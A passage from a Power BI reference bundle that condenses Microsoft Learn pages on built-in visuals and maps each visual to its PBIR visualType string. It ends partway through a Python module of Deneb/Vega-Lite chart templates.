**visualType (PBIR):** `qnaVisual`

**Answers:** How do I add a Q&A visual? How do I turn an answer into a normal visual? When is Q&A retired?

**Use it for:** natural-language questions answered as charts.  **Avoid when:** building new reports; Microsoft says Q&A is going away and points to Copilot.
**Setup:** Q&A icon (hidden by default; restore via Visualizations … > Restore default visuals). Parts: question box, suggestions, convert icon, gear (Tooling pane).
**Variants:** None.

## Key points
- Type a visual type in the question ("as a column chart").
- Supports themes, cross-filter/highlight, bookmarks.
- Convert icon turns the answer into a standard visual (edit permission needed).
- Tooling pane: teach terms, manage suggested questions, review asked questions.

## Limitations
- Retirement date conflict on Learn: this page says February 2027; the visualizations overview says December 2026.
~~~~~

### A.47 `references/learn/visuals/r-visual.md`

~~~~~markdown
# R visual (retiring May 2027)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/service-r-visuals and https://learn.microsoft.com/en-us/power-bi/create-reports/desktop-r-visuals (updated 2026-11)

**visualType (PBIR):** `scriptVisual`

**Answers:** How do I add an R visual? Which packages work in the service? Who can view R visuals?

**Use it for:** custom statistical plots from R.  **Avoid when:** building anything new: R and Python visuals retire May 2027; use built-in, custom visuals or Fabric notebooks.
**Setup:** R visual > Enable; fields to Values arrive as data frame `dataset` (not summarized by default); write script, Run.
**Variants:** None.

## Key points
- Install R separately; check Options > R scripting. Service runs R 4.3.3.
- Created in Desktop only, then published.
- Desktop: any package; service: only the supported package list, no private packages.
- Viewing in service: Pro/PPU, or Fabric/Premium workspace for free users.
- Service sandbox blocks internet; security prompt on first view.

## Limitations
- Input 150,000 rows (250 MB in service); output 2 MB in Desktop; 72 DPI; default device only.
- Timeout 60 s (service), 5 min (Desktop).
- Not interactive: no tooltips or cross-filtering out.
- No column renaming or Time type; not in Publish to web, printing or AS DirectQuery.
~~~~~

### A.48 `references/learn/visuals/relative-date-slicer.md`

~~~~~markdown
# Relative date slicer
Source: https://learn.microsoft.com/en-us/power-bi/visuals/desktop-slicer-filter-date-range (last updated 2026-11-17)

**visualType (PBIR):** `slicer` (relative date is a style set in the slicer's options)

**Answers:** How do I show the last N months? Months vs Months (Calendar)? What is the Date picker style?

**Use it for:** filters relative to today (or first/last date in data with Date picker).  **Avoid when:** the field is an auto date/time hierarchy; use the date column.
**Field wells:** Field (date column). Also available in the Filters pane (Filter type: Relative date).
**Variants:** Relative Date (Last/Next/This + number + period) or Date picker (anchor Today/First/Last date).

## Key points
- Periods: Days, Weeks, Weeks (Calendar), Months, Months (Calendar), Years, Years (Calendar). Calendar = complete periods only.
- Page shows LASTNONBLANK / LASTNONBLANKVALUE DAX for latest values.

## Limitations
- Date type only; no auto date/time hierarchies; no time zone info.
- Relative ranges use UTC once published; weeks start Sunday (not changeable).
~~~~~

### A.49 `references/learn/visuals/ribbon-chart.md`

~~~~~markdown
# Ribbon chart
Source: https://learn.microsoft.com/en-us/power-bi/visuals/desktop-ribbon-charts (last updated 2026-11-27)

**visualType (PBIR):** `ribbonChart`

**Answers:** When should I use a ribbon chart to show rank changes over time? How do I format the ribbons?

**Use it for:** showing which category ranks highest in each period and how ranks change.
**Field wells:** X-axis (time levels); Legend (category); Y-axis (measure).
**Variants:** None listed.

## Key points
- The top-ranked category is always drawn on top in each period; ribbon width = value.
- Format options are like a stacked column chart.
- Ribbons card: Spacing (gap as % of max column height), Match series color (off = gray ribbons), Transparency (default 30), Border (off by default).
- No Y-axis labels, so add data labels and set display units.

## Limitations
- None listed.
~~~~~

### A.50 `references/learn/visuals/scatter-bubble-dot-plot.md`

~~~~~markdown
# Scatter, bubble and dot plot charts
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-scatter (last updated 2026-11-27)

**visualType (PBIR):** `scatterChart` (bubble and dot plot are the same type)

**Answers:** How do I turn a scatter into a bubble chart? When do I use a dot plot? Why does my scatter show only one point?

**Use it for:** relationships between two numeric values; many data points without a time dimension.
**Field wells:** Values (unique ID: what each point is); X Axis; Y Axis; Legend (color groups); Size (bubbles only); Tooltips.
**Variants:** Scatter; Bubble (adds Size); Dot plot (categorical field on X).

## Key points
- Up to 10,000 data points (General > Advanced options).
- Bubble scaling (Visual > Markers): Auto, Magnitude, Data range.
- Auto-fit markers keeps edge markers visible.
- Analytics pane: trend, constant, min/max/average/median, percentile lines and symmetry shading.
- Marker shapes help accessibility; log scale on X is supported.

## Limitations
- Load time rises with point count; test near the maximum, including on mobile.
- One point only? Add a unique field (e.g. an index column) to Values.
~~~~~

### A.51 `references/learn/visuals/shape-map.md`

~~~~~markdown
# Shape map
Source: https://learn.microsoft.com/en-us/power-bi/visuals/desktop-shape-map (last updated 2026-11-27). The map overview labels it preview.

**visualType (PBIR):** `shapeMap`

**Answers:** How do I color regions with a custom TopoJSON/GeoJSON map? Which projections exist? What's the point limit?

**Use it for:** comparing regions by color, including custom maps (floor plans, seating, territories).
**Field wells:** Location; Color saturation (measure); Legend (optional); Tooltips.
**Variants:** Built-in maps (e.g. USA, Italy, Mexico), custom map (uploaded TopoJSON/GeoJSON), URL map (also via a measure with fx). Projections: Equirectangular, Mercator, Orthographic.

## Key points
- Format > Map settings: map type, view map keys (region names to match), projection.
- Custom maps can be downloaded and edited from Map settings.
- With Location only, use Default color fx for gradients; blank-area and border colors configurable.

## Limitations
- Legend classification works only when Color saturation is set.
- Max 1,500 data points.
- Use three-letter country codes; two-letter may not match.
~~~~~

### A.52 `references/learn/visuals/slicer-visual.md`

~~~~~markdown
# Slicer visual (classic slicer)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-slicer-visual (last updated 2026-11-17)

**visualType (PBIR):** `slicer`

**Answers:** Which slicer style fits which data type? How do I make a slicer single-select? How do date picker and relative date slicers stay current?

**Use it for:** the foundational slicer for text, number and date columns.  **Avoid when:** you want images/rich formatting (List slicer), button styling (Button slicer), or typed input (Input slicer).
**Field wells:** Field (one).
**Variants:** Dropdown, Vertical list (both support hierarchies); Tile; Between, Before, After (numbers, dates); Relative date; Relative time (DateTime); Date picker. Change under Format > Visual > Slicer settings > Options > Style.

## Key points
- Dropdown saves space and has search; vertical list shows checkboxes and supports hierarchies.
- Tile: compact button-like layout, responsive layout available.
- Between/Before/After: slider plus input boxes (Before/After single handle).
- Date picker: anchored on today, first or last date with offsets; calendar and slider; Single date option; recalculates on load and in pinned tiles.
- Ctrl for multi-select; Single select turns checkboxes into radio buttons; optional "Select all"; sort asc/desc.

## Limitations
- Date picker slicers don't filter other date picker slicers.
- Tile, Between/Before/After, relative and date picker styles don't support hierarchies.
- Responsive layout only for tile and numeric range.
~~~~~

### A.53 `references/learn/visuals/slicers-overview.md`

~~~~~markdown
# Slicers overview
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-slicers (last updated 2026-11-17)

**visualType (PBIR):** Slicer visual `slicer` · Button slicer `advancedSlicerVisual` · List slicer `listSlicer` · Input slicer `textSlicer` · numeric range and relative date are styles of `slicer`

**Answers:** Which slicer should I use? How do I sync a slicer across pages? What does Select all actually filter?

**Slicer family:** [Slicer visual](slicer-visual.md) (list, tile, dropdown, between, date picker, relative date/time) · [Button slicer](button-slicer.md) · [List slicer](list-slicer.md) · [Input slicer](input-slicer.md) · [Numeric range](numeric-range-slicer.md) · [Relative date](relative-date-slicer.md).

## Key points
- Slicer visual defaults: vertical list for text, Between for numbers, date picker for dates.
- Sync: View > Sync slicers; choose Sync/Visible per page; separate slicers can sync by group name.
- Apply all / Clear all slicer buttons: Insert > Buttons.
- Edit interactions: set None for visuals a slicer shouldn't filter.
- Field parameters can drive a slicer.
- Paste many values into Slicer, List and Button slicers (up to 2,000; not Input slicer).
- Search via … > Search or Ctrl+F; eraser icon clears.
- Select all applies no filter; deselecting items afterwards makes an "is not" filter.
- Show selected first: List and Button slicers.
~~~~~

### A.54 `references/learn/visuals/small-multiples.md`

~~~~~markdown
# Small multiples
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-small-multiples (last updated 2026-11-27)

**visualType (PBIR):** none. Small multiples is a setting on `columnChart`, `barChart`, `lineChart`, `areaChart` and their variants, not a visual type

**Answers:** Which visuals support small multiples? How big can the grid be? Why do axes line up across panels?

**Use it for:** splitting one chart into panels, one per value of a field. (A feature of several visuals, not a visual of its own.)
**Field wells:** Small multiples (the splitting field).
**Variants:** Bar, column, line and area charts only.

## Key points
- Default grid 2×2; Small multiples card allows up to 6×6; extra panels load on scroll.
- Panels fill left→right, top→bottom in sort order.
- Axes are synced: one Y-axis per row, one X-axis per column.
- Style titles in the Small multiple title card.
- Live connections need Analysis Services 2016+ (tabular) or 2019+ (multidimensional).

## Limitations
- No hierarchical axes (labels concatenate); titles lack display units/decimals/format.
- Disabled: scroll-to-load categories, Analyze/Summarize menu items, rectangle multi-select, axis zoom, concatenate labels, stacked total labels, zoom sliders, trend lines, forecasting.
- "Show items with no data" may misbehave; high-density sampling toggle isn't supported.
~~~~~

### A.55 `references/learn/visuals/smart-narrative.md`

~~~~~markdown
# Smart narrative / Narrative visual (custom mode)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-smart-narrative (last updated 2026-11-27)

**visualType (PBIR):** `aiNarratives` (same type for custom and Copilot modes)

**Answers:** How do I add an auto-generated text summary of a visual or page? How do I insert a live value into the text? How do I add a summary icon to a visual header?

**Use it for:** text summaries that update with data and filters.
**Field wells:** None; dynamic values are built from a field/measure plus a summarization.
**Variants:** Custom mode (this note); Copilot mode ([copilot-narrative.md](copilot-narrative.md)).

## Key points
- Add the Narrative visual (choose Custom from the Copilot dropdown if needed), or right-click a visual > Summarize.
- Edit like a text box; insert, name and format dynamic values.
- Up to 4 summaries per visual and 16 per page.
- Updates with cross-filtering.
- Header icon: General > Header icons > Icons > Smart narrative.

## Limitations
- Not for: dashboard pinning, data-bound titles, Publish to web, Report Server, on-prem AS, live connection to Azure AS/SSAS, multidimensional sources.
- Doesn't summarize key influencers, tables, matrices, R/Python, custom visuals, or cards with non-numeric measures; multi-row card up to 3 categorical fields.
- No calculation groups, on-the-fly calculations or complex measures.
- Can't cross-filter out of it; auto-generated values can't be renamed or edited.
~~~~~

### A.56 `references/learn/visuals/table.md`

~~~~~markdown
# Table
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-tables (last updated 2026-11-27)

**visualType (PBIR):** `tableEx`

**Answers:** How do I build a table with several measures? How do I change what the total row shows? How do I copy cell values?

**Use it for:** exact values; several measures across one category.
**Field wells:** Columns (one field per column, drag to reorder).
**Variants:** None (matrix is separate: [matrix.md](matrix.md)).

## Key points
- Format: grid lines, column headers (font, background, alignment, text wrap), per-column settings via Specific column.
- Conditional formatting: background gradients, data bars, icons, font color, web URLs; totals included.
- Custom totals (built on visual calculations): sum, average, min, max, count distinct, count, none.
- Column width: Auto-size (Fit to content, Grow to fit, Fixed width), custom widths, separate mobile width.
- Right-click to copy a value or selection (selection keeps formatting).
- Filter action button lets readers filter without the Filters pane.

## Limitations
- Custom totals: not in Explore; table/matrix only; numeric columns only; field formatting not carried over.
- Auto-size reads only the first 20 columns and 50 rows.
- One alignment per column; newlines ignored unless Text wrap is on.
- Viewer column-width changes last only for the session.
~~~~~

### A.57 `references/learn/visuals/text-box-and-shapes.md`

~~~~~markdown
# Text boxes and shapes
Source: https://learn.microsoft.com/en-us/power-bi/create-reports/power-bi-reports-add-text-and-shapes (last updated 2026-11-20)

**visualType (PBIR):** text box `textbox`; shapes `shape`

**Answers:** How do I add a text box? How do I show a measure value inside text? How do I add shapes?

**Use it for:** titles, notes and narrative text; shapes to highlight or structure a page.
**Setup:** Desktop: Insert > Text box; Insert > Elements > Shapes. Service (edit mode): Text box / Shapes on the top menu. Dynamic values: Format > General > Values (fx) to pick a measure.
**Variants:** Text box; shapes (rectangle, oval, line, arrows…); smart narrative ([smart-narrative.md](smart-narrative.md)).

## Key points
- Needs edit permission.
- Text: color, size, sub/superscript, alignment, nested lists (Word lists keep formatting).
- Measure values follow filters; set units, decimals (0–15), colors; dynamic format strings honored.
- Shapes: rotation, text, shadow, exact size/position.
- Text boxes can be pinned to dashboards.

## Limitations
- Shapes can't be pinned to dashboards (except as part of a pinned live page).
~~~~~

### A.58 `references/learn/visuals/treemap.md`

~~~~~markdown
# Treemap
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-treemaps (last updated 2026-11-27)

**visualType (PBIR):** `treemap`

**Answers:** When is a treemap better than a bar chart? How do I add a second level? Why can't I use Color saturation with Details?

**Use it for:** large hierarchical data and part-to-whole proportions, using size and color.
**Field wells:** Category (branches); Details (leaves inside each branch); Values (size); Tooltips.
**Variants:** None listed.

## Key points
- Rectangles are ordered largest to smallest from the top-left.
- Selecting a Category or Details item cross-filters/highlights other visuals.
- Conditional colors: remove Details, then Format > Visual > Colors > fx (color scale).

## Limitations
- Color saturation and Details can't be used together.
~~~~~

### A.59 `references/learn/visuals/visualizations-overview.md`

~~~~~markdown
# Power BI visualization types (catalog)
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-types-for-reports-and-q-and-a (last updated 2026-12-19; canonical …/power-bi-visualizations-overview)

**Answers:** Which built-in visual fits my data? Which visuals are preview or being retired? Where are the details for each?

## By category (links go to the notes in this folder)
**Comparison and trends**
- [Column/bar](column-bar-chart.md): compare categories (column for time, bar for long names).
- [Line](line-chart.md): trend over time. [Area](area-chart.md): magnitude of change; stacked for totals.
- [Combo](combo-chart.md): column + line with different ranges.
- [Ribbon](ribbon-chart.md): rank changes over time. [Waterfall](waterfall-chart.md): running total of ups and downs.

**Part-to-whole**: [Pie/donut](pie-donut-chart.md) (few categories), [Treemap](treemap.md) (hierarchy), [Funnel](funnel-chart.md) (stages).

**Distribution and relationships**: [Scatter/bubble/dot plot](scatter-bubble-dot-plot.md), [Gantt (preview)](gantt.md).

**Tables**: [Table](table.md) (exact values), [Matrix](matrix.md) (pivot with drill).

**Maps**: see [maps-overview.md](maps-overview.md).

**Cards, KPIs, gauges**: [Card](card.md) (trend charts in preview), [KPI](kpi.md), [Gauge](gauge.md), [Goals](goals-scorecards.md).

**AI visuals**: [Decomposition tree](decomposition-tree.md), [Key influencers](key-influencers.md), [Smart narrative](smart-narrative.md) / [Copilot narrative](copilot-narrative.md), [Anomaly detection](anomaly-detection.md).

**Filtering**: [Slicers](slicers-overview.md).

**Other**: [Image](image.md), [Text box & shapes](text-box-and-shapes.md), [Buttons](buttons.md), [Navigators](page-and-bookmark-navigators.md), [Paginated report](paginated-report-visual.md), [Q&A (retiring)](q-and-a.md), [R](r-visual.md) / [Python](python-visual.md) (retiring May 2027), [Power Apps](power-apps-visual.md), [Power Automate](power-automate-visual.md) (not on the overview page).

**Features, not visuals**: [small multiples](small-multiples.md), visual calculations, Analytics pane, tooltips.

## Notes
- Preview visuals show "(Preview)"; Desktop may need preview features on.
- More visuals: AppSource or custom visuals.
- Learn pages don't list the `visualType` names used in PBIR. Each note has a **visualType (PBIR)** line, and [visualtype-reference.md](visualtype-reference.md) has the full lookup table.
~~~~~

### A.60 `references/learn/visuals/visualtype-reference.md`

~~~~~markdown
# visualType reference (PBIR `visual.json`)

**Sources:**
- PBIR visual configuration schema: https://github.com/microsoft/json-schemas/tree/main/fabric/item/report/definition/visualConfiguration (version 2.8.0). Its changelog is in the visualContainer folder (version 2.13.0, September 2026).
- Microsoft's report theme schema, whose `visualStyles` keys use the same names: https://github.com/microsoft/powerbi-desktop-samples/tree/main/Report%20Theme%20JSON%20Schema (`reportThemeSchema-2.160.json`).
- Both checked 2026-12-19.

**Answers:** What `visualType` string do I write in `visual.json` for a given visual? What visual is a `visualType` I found in a PBIR file? Which visuals have no listed name?

## How it's defined
- In `visual.json`, `visual.visualType` is required. The PBIR schema types it as a plain string described only as "Name of the visual". **The PBIR schema does not list the allowed values.**
- The PBIR changelog names some types in passing: `cardVisual`, `azureMap`, `listSlicer`, `textSlicer`, `advancedSlicerVisual`. It also notes "Button slicer GA" and "Input slicer GA".
- The full list below comes from the theme schema's `visualStyles` keys. Those keys are the visual type names that themes target.
- `autoSelectVisualType` (boolean) means Power BI chose the type itself from the data.
- Custom and AppSource visuals use their own visual GUID-style names. They are not in either schema.

## Lookup table

| visualType | Visual | Note |
|---|---|---|
| `actionButton` | Button | [buttons.md](buttons.md) |
| `advancedSlicerVisual` | Button slicer (preview name: advanced slicer) | [button-slicer.md](button-slicer.md) |
| `aiNarratives` | Narrative visual (smart narrative custom mode and Copilot mode) | [smart-narrative.md](smart-narrative.md), [copilot-narrative.md](copilot-narrative.md) |
| `areaChart` | Area chart | [area-chart.md](area-chart.md) |
| `azureMap` | Azure Maps | [azure-maps.md](azure-maps.md) |
| `barChart` | Stacked bar chart | [column-bar-chart.md](column-bar-chart.md) |
| `bookmarkNavigator` | Bookmark navigator | [page-and-bookmark-navigators.md](page-and-bookmark-navigators.md) |
| `card` | Card (legacy) | [card.md](card.md) |
| `cardVisual` | Card (new card visual) | [card.md](card.md) |
| `clusteredBarChart` | Clustered bar chart | [column-bar-chart.md](column-bar-chart.md) |
| `clusteredColumnChart` | Clustered column chart | [column-bar-chart.md](column-bar-chart.md) |
| `columnChart` | Stacked column chart | [column-bar-chart.md](column-bar-chart.md) |
| `decompositionTreeVisual` | Decomposition tree | [decomposition-tree.md](decomposition-tree.md) |
| `donutChart` | Donut chart | [pie-donut-chart.md](pie-donut-chart.md) |
| `filledMap` | Filled map | [filled-map.md](filled-map.md) |
| `funnel` | Funnel chart | [funnel-chart.md](funnel-chart.md) |
| `ganttChart` | Gantt (preview) | [gantt.md](gantt.md) |
| `gauge` | Gauge | [gauge.md](gauge.md) |
| `hundredPercentStackedAreaChart` | 100% stacked area chart | [area-chart.md](area-chart.md) |
| `hundredPercentStackedBarChart` | 100% stacked bar chart | [column-bar-chart.md](column-bar-chart.md) |
| `hundredPercentStackedColumnChart` | 100% stacked column chart | [column-bar-chart.md](column-bar-chart.md) |
| `image` | Image | [image.md](image.md) |
| `keyDriversVisual` | Key influencers | [key-influencers.md](key-influencers.md) |
| `kpi` | KPI | [kpi.md](kpi.md) |
| `lineChart` | Line chart | [line-chart.md](line-chart.md) |
| `lineClusteredColumnComboChart` | Line and clustered column chart | [combo-chart.md](combo-chart.md) |
| `lineStackedColumnComboChart` | Line and stacked column chart | [combo-chart.md](combo-chart.md) |
| `listSlicer` | List slicer | [list-slicer.md](list-slicer.md) |
| `map` | Map (Bing bubble map) | [map-bubble.md](map-bubble.md) |
| `multiRowCard` | Multi-row card (legacy) | [card.md](card.md) |
| `pageNavigator` | Page navigator | [page-and-bookmark-navigators.md](page-and-bookmark-navigators.md) |
| `pieChart` | Pie chart | [pie-donut-chart.md](pie-donut-chart.md) |
| `pivotTable` | Matrix | [matrix.md](matrix.md) |
| `pythonVisual` | Python visual | [python-visual.md](python-visual.md) |
| `qnaVisual` | Q&A | [q-and-a.md](q-and-a.md) |
| `rdlVisual` | Paginated report visual | [paginated-report-visual.md](paginated-report-visual.md) |
| `ribbonChart` | Ribbon chart | [ribbon-chart.md](ribbon-chart.md) |
| `scatterChart` | Scatter, bubble and dot plot | [scatter-bubble-dot-plot.md](scatter-bubble-dot-plot.md) |
| `scorecard` | Goals (metrics) visual | [goals-scorecards.md](goals-scorecards.md) |
| `scriptVisual` | R visual | [r-visual.md](r-visual.md) |
| `shape` | Shape | [text-box-and-shapes.md](text-box-and-shapes.md) |
| `shapeMap` | Shape map | [shape-map.md](shape-map.md) |
| `slicer` | Slicer visual (incl. numeric range, relative date, date picker styles) | [slicer-visual.md](slicer-visual.md) |
| `stackedAreaChart` | Stacked area chart | [area-chart.md](area-chart.md) |
| `tableEx` | Table | [table.md](table.md) |
| `textSlicer` | Input slicer (preview name: text slicer) | [input-slicer.md](input-slicer.md) |
| `textbox` | Text box | [text-box-and-shapes.md](text-box-and-shapes.md) |
| `treemap` | Treemap | [treemap.md](treemap.md) |
| `waterfallChart` | Waterfall chart | [waterfall-chart.md](waterfall-chart.md) |

The theme schema's other `visualStyles` keys are not visuals: `page`, `report`, `filter`, `group`.

## Not visual types
- **Small multiples:** a setting on bar, column, line and area charts.
- **Anomaly detection:** the `anomalyDetection` formatting object on `lineChart`.

## Not listed in either schema
- ArcGIS for Power BI, the Power Apps visual and the Power Automate visual. These are packaged like custom visuals, so their names don't appear in Microsoft's schemas. To get the exact string, add one to a report, save it as PBIR, and read its `visual.json`.

## Caveats
- The theme schema keys are the names themes target. Microsoft doesn't publish a separate list of the names PBIR writes. For an important name, confirm it in a `visual.json` from your own project.
- Two of the mappings rest on naming rather than an explicit statement. `advancedSlicerVisual` is the Button slicer: the changelog adds the "advanced slicer" in preview, and later a "Button slicer" goes GA with no new type name. `scorecard` is the Goals visual.
~~~~~

### A.61 `references/learn/visuals/waterfall-chart.md`

~~~~~markdown
# Waterfall chart
Source: https://learn.microsoft.com/en-us/power-bi/visuals/power-bi-visualization-waterfall-charts (last updated 2026-11-27)

**visualType (PBIR):** `waterfallChart`

**Answers:** How do I show a running total built from increases and decreases? How do I limit the breakdown to top contributors? How do I change sort order?

**Use it for:** how a start value moves through positive and negative changes to an end value (bridge chart).
**Field wells:** Category (e.g. month); Breakdown (splits each step into contributors); Y-axis (measure); Tooltips.
**Variants:** None listed.

## Key points
- Increases and decreases are color-coded; the total column sits on the axis.
- Category sorts ascending at first; change via … > Sort axis.
- Breakdown splits each step by contributor; Format > Breakdown > Maximum breakdowns keeps the top N by absolute value and groups the rest as "Other".

## Limitations
- None listed.
~~~~~

---

## Appendix B. Code templates

Write each block to `<skill>/references/custom-visuals/<file>`. All were tested: the Deneb templates compile and render in Vega 6 / Vega-Lite 6, and the PBIR helpers come from a generator whose report passed `powerbi-report-author validate` with 0 errors and rendered in Power BI Desktop.

### B. `references/custom-visuals/deneb_templates.py`

~~~~~python
"""Generic Deneb spec templates (Vega-Lite 6 / Vega 6) for charts Power BI has no built-in visual for.

Every function takes the *display names* of the fields bound to the Deneb visual (the nativeQueryRef).
Deneb renames . [ ] \\ and " in field names to _, so always go through fld().
Use the house palette and fonts from the dashboard skill's theme, passed to config().
"""
import re

VL = "https://vega.github.io/schema/vega-lite/v6.json"
VEGA = "https://vega.github.io/schema/vega/v6.json"
CLASSIC10 = ["#4E79A7", "#F28E2B", "#E15759", "#76B7B2", "#59A14F", "#EDC949", "#AF7AA1", "#FF9DA7", "#9C755F", "#BAB0AC"]
GOOD, BAD, INK, MUTED, GRID = "#59A14F", "#E15759", "#1A1A1A", "#605E5C", "#EDEBE9"


def fld(name):
    """The field name as Deneb delivers it."""
    return re.sub(r'[.\[\]\\"]', "_", name)


def _d(name):
    return 'datum["' + fld(name) + '"]'


def config(palette=CLASSIC10, font="Arial", accent="#004077"):
    """Shared jsonConfig. Legends wrap in up to 3 columns (this also applies to Vega legends)."""
    return {"autosize": {"type": "fit", "contains": "padding"},
            "padding": {"left": 4, "right": 10, "top": 6, "bottom": 4},
            "view": {"stroke": "transparent"}, "font": font,
            "axis": {"labelColor": MUTED, "labelFontSize": 11, "titleColor": MUTED, "domainColor": "#C8C6C4",
                     "tickColor": "#C8C6C4", "gridColor": GRID, "title": None},
            "axisX": {"grid": False, "labelAngle": 0},
            "axisY": {"domain": False, "ticks": False, "labelPadding": 6, "tickCount": 5},
            "legend": {"orient": "top", "direction": "horizontal", "labelColor": "#3B3A39", "labelFontSize": 11,
                       "symbolType": "circle", "labelLimit": 190, "columnPadding": 14, "columns": 3},
            "range": {"category": palette},
            "line": {"strokeWidth": 2.5}, "point": {"size": 40, "filled": True}}


def _x(x):
    return {"field": fld(x), "type": "ordinal", "sort": "ascending", "title": None}


# ---------------------------------------------------------------- comparison against a target

def bullet(label, value, target, rule, value_text, target_text, met, sort=None):
    """Bullet chart, one row per item, each row on its own scale (units can differ).
    rule: field holding ">=" (higher is better) or "<="; met: field holding 1 / 0."""
    band = {"type": "bar", "height": {"band": 0.62}, "cornerRadius": 3}

    def x(f):
        return {"field": f, "type": "quantitative", "scale": {"domain": [0, 1.75]}, "axis": None}

    y = {"field": fld(label), "type": "nominal", "title": None,
         "sort": {"field": fld(sort), "op": "min", "order": "ascending"} if sort else None,
         "axis": {"labelLimit": 200, "domain": False, "ticks": False, "labelFontSize": 11.5, "labelColor": INK}}
    return {"$schema": VL, "data": {"name": "dataset"},
            "transform": [
                {"filter": f"isValid({_d(value)})"},
                {"calculate": _d(value), "as": "val"}, {"calculate": _d(target), "as": "tgt"},
                {"calculate": "min(datum.val, datum.tgt, 0)", "as": "lo0"},
                {"calculate": "max(datum.val, datum.tgt, 0)", "as": "hi0"},
                {"calculate": "(datum.hi0 - datum.lo0) || 1", "as": "sp"},
                {"calculate": "datum.lo0 - 0.15 * datum.sp", "as": "lo"},
                {"calculate": "datum.hi0 + 0.15 * datum.sp", "as": "hi"},
                {"calculate": "(datum.val - datum.lo) / (datum.hi - datum.lo)", "as": "pv"},
                {"calculate": "(datum.tgt - datum.lo) / (datum.hi - datum.lo)", "as": "pt"},
                {"calculate": "(0 - datum.lo) / (datum.hi - datum.lo)", "as": "pz"},
                {"calculate": f"{_d(rule)} == '<='", "as": "lowGood"},
                {"calculate": "datum.lowGood ? 0 : datum.pt", "as": "g0"}, {"calculate": "datum.lowGood ? datum.pt : 1", "as": "g1"},
                {"calculate": "datum.lowGood ? datum.pt : 0", "as": "r0"}, {"calculate": "datum.lowGood ? 1 : datum.pt", "as": "r1"},
                {"calculate": f"{_d(value_text)} + '  vs ' + {_d(target_text)}", "as": "lbl"},
                {"calculate": f"{_d(met)} == 1", "as": "isMet"}],
            "encoding": {"y": y},
            "layer": [
                {"mark": band, "encoding": {"x": x("r0"), "x2": {"field": "r1"}, "color": {"value": "#F2B8B5"}}},
                {"mark": band, "encoding": {"x": x("g0"), "x2": {"field": "g1"}, "color": {"value": "#B7DCAB"}}},
                {"mark": {"type": "bar", "height": {"band": 0.22}}, "encoding": {"x": x("pz"), "x2": {"field": "pv"}, "color": {"value": "#3B3A39"}}},
                {"mark": {"type": "tick", "thickness": 1, "size": 30, "color": "#8A8886"}, "encoding": {"x": x("pz")}},
                {"mark": {"type": "tick", "thickness": 3, "size": 22, "color": INK}, "encoding": {"x": x("pt")}},
                {"mark": {"type": "text", "align": "left", "fontWeight": "bold", "fontSize": 11.5},
                 "encoding": {"x": {"datum": 1.04, "type": "quantitative", "scale": {"domain": [0, 1.75]}, "axis": None},
                              "text": {"field": "lbl"},
                              "color": {"condition": {"test": "datum.isMet", "value": "#2E7D32"}, "value": "#C41424"}}}]}


def dumbbell(x, a, b, a_label="A", b_label="B", scale=1, fmt="$,.1f", suffix="M"):
    """Two values per period joined by a line coloured by which is larger, with the gap written above.
    Best when the gaps are big relative to the axis; small gaps hide under the dots."""
    yax = {"type": "quantitative", "scale": {"zero": False}, "axis": {"format": fmt.replace(".1f", ".0f"), "tickCount": 4}}
    return {"$schema": VL, "data": {"name": "dataset"},
            "transform": [{"calculate": f"{_d(a)} / {scale}", "as": "a"}, {"calculate": f"{_d(b)} / {scale}", "as": "b"},
                          {"filter": "isValid(datum.a) && isValid(datum.b)"}, {"calculate": "datum.a - datum.b", "as": "gap"}],
            "layer": [
                {"mark": {"type": "rule", "strokeWidth": 7, "strokeCap": "round"},
                 "encoding": {"x": _x(x), "y": dict(yax, field="a"), "y2": {"field": "b"},
                              "color": {"condition": {"test": "datum.gap < 0", "value": BAD}, "value": GOOD}}},
                {"transform": [{"fold": ["a", "b"], "as": ["k", "v"]},
                               {"calculate": f"datum.k == 'a' ? '{a_label}' : '{b_label}'", "as": "Series"}],
                 "mark": {"type": "point", "filled": True, "size": 40, "opacity": 1, "stroke": "#FFFFFF", "strokeWidth": 1},
                 "encoding": {"x": _x(x), "y": dict(yax, field="v"),
                              "color": {"field": "Series", "type": "nominal", "title": None,
                                        "scale": {"domain": [a_label, b_label], "range": [CLASSIC10[0], CLASSIC10[1]]}}}},
                {"transform": [{"calculate": "max(datum.a, datum.b)", "as": "top"},
                               {"calculate": f'(datum.gap >= 0 ? "+" : "−") + format(abs(datum.gap), "{fmt.replace("$", "")}")', "as": "gl"}],
                 "mark": {"type": "text", "dy": -9, "fontSize": 10, "fontWeight": "bold"},
                 "encoding": {"x": _x(x), "y": dict(yax, field="top"), "text": {"field": "gl"},
                              "color": {"condition": {"test": "datum.gap < 0", "value": "#C41424"}, "value": "#2E7D32"}}}]}


# ---------------------------------------------------------------- flows and part-to-whole

def sankey(side, source_value, category, amount, scale=1e6, suffix="M", left_color="#4E79A7", right_color="#F28E2B", mid_label="Total"):
    """Three-column Sankey (Vega): sources -> one middle node -> uses. Rows where side == source_value go left.
    A balancing node (Deficit on the left, Surplus on the right) appears when the two sides differ."""
    color = (f"datum.Category == 'Deficit' ? '{BAD}' : datum.Category == 'Surplus' ? '{GOOD}' : "
             f"datum.side == 'left' ? '{left_color}' : '{right_color}'")
    fmt = f"format(datum.v, '$,.1f') + '{suffix}'"
    return {
        "$schema": VEGA, "autosize": "none", "padding": {"left": 4, "right": 4, "top": 18, "bottom": 6},
        "width": {"signal": "pbiContainerWidth - 8"}, "height": {"signal": "pbiContainerHeight - 24"},
        "signals": [
            {"name": "nodeW", "value": 12},
            {"name": "total", "update": "length(data('meta')) ? data('meta')[0].T : 1"},
            {"name": "nmax", "update": "length(data('meta')) ? data('meta')[0].N : 1"},
            {"name": "gapV", "update": "total * 0.025"},
            {"name": "k", "update": "height / (total + gapV * (nmax - 1))"},
            {"name": "midOff", "update": "gapV * (nmax - 1) / 2"},
            {"name": "xM", "update": "width / 2 - nodeW / 2"}, {"name": "xR", "update": "width - nodeW"}],
        "data": [
            {"name": "dataset"},
            {"name": "flows", "source": "dataset", "transform": [
                {"type": "formula", "as": "side", "expr": f"{_d(side)} == '{source_value}' ? 'left' : 'right'"},
